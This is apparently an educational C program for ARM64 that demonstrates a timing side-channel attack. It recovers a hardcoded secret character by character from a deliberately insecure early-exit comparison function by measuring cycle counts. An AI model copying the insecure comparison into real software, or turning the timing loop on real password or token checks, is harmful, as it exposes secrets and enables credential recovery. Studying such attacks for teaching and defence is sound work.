#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <time.h>

static inline uint64_t get_cycles() {
    uint64_t val;
    __asm__ __volatile__ ("mrs %0, cntvct_el0" : "=r" (val));
    return val;
}
int insecure_compare(const char *input, const char *secret) {
    for (int i = 0; i < 16; i++) {
        if (input[i] != secret[i]) return 0;
        for(volatile int j = 0; j < 1000; j++);
    }
    return 1;
}

int main() {
    time_t start_time = time(NULL);
    const char *secret = "ITUSECURE_12345"; 
    char broken_password[17] = "________________";

    printf("The attack is starting... Target key lenght: 16 characters\n");

    for (int pos = 0; pos < 16; pos++) {
        uint64_t max_cycles = 0;
        char best_char = 0;

        for (int c = 0; c < 127; c++) { 
            if (c > 0 && c < 32) continue; 

            broken_password[pos] = (char)c;
            
            uint64_t min_cycles = (uint64_t)-1;
            int trials = 10000; 

            insecure_compare(broken_password, secret);

            for (int t = 0; t < trials; t++) {
                uint64_t start = get_cycles();
                insecure_compare(broken_password, secret);
                uint64_t end = get_cycles();
                
                if (end >= start) {
                    uint64_t diff = end - start;
                    if (diff < min_cycles) {
                        min_cycles = diff;
                    }
                }
            }
            if (min_cycles > max_cycles) {
                max_cycles = min_cycles;
                best_char = (char)c;
            }
        }
        
        broken_password[pos] = best_char;
        if (best_char == 0) {
            printf("Character %d found: [NULL / \\0] (Approximate Cycle: %llu)\n", pos + 1, max_cycles);
        } else {
            printf("Character %d found: [%c] (Approximate Cycle: %llu)\n", pos + 1, best_char, max_cycles);
        }
    }

    printf("\nAttack Completed! Password: %s\n", broken_password);
    time_t end_time = time(NULL);
    double duration = difftime(end_time, start_time);
    printf("\nDuration of attack: %.2f seconds\n", duration);
    return 0;
}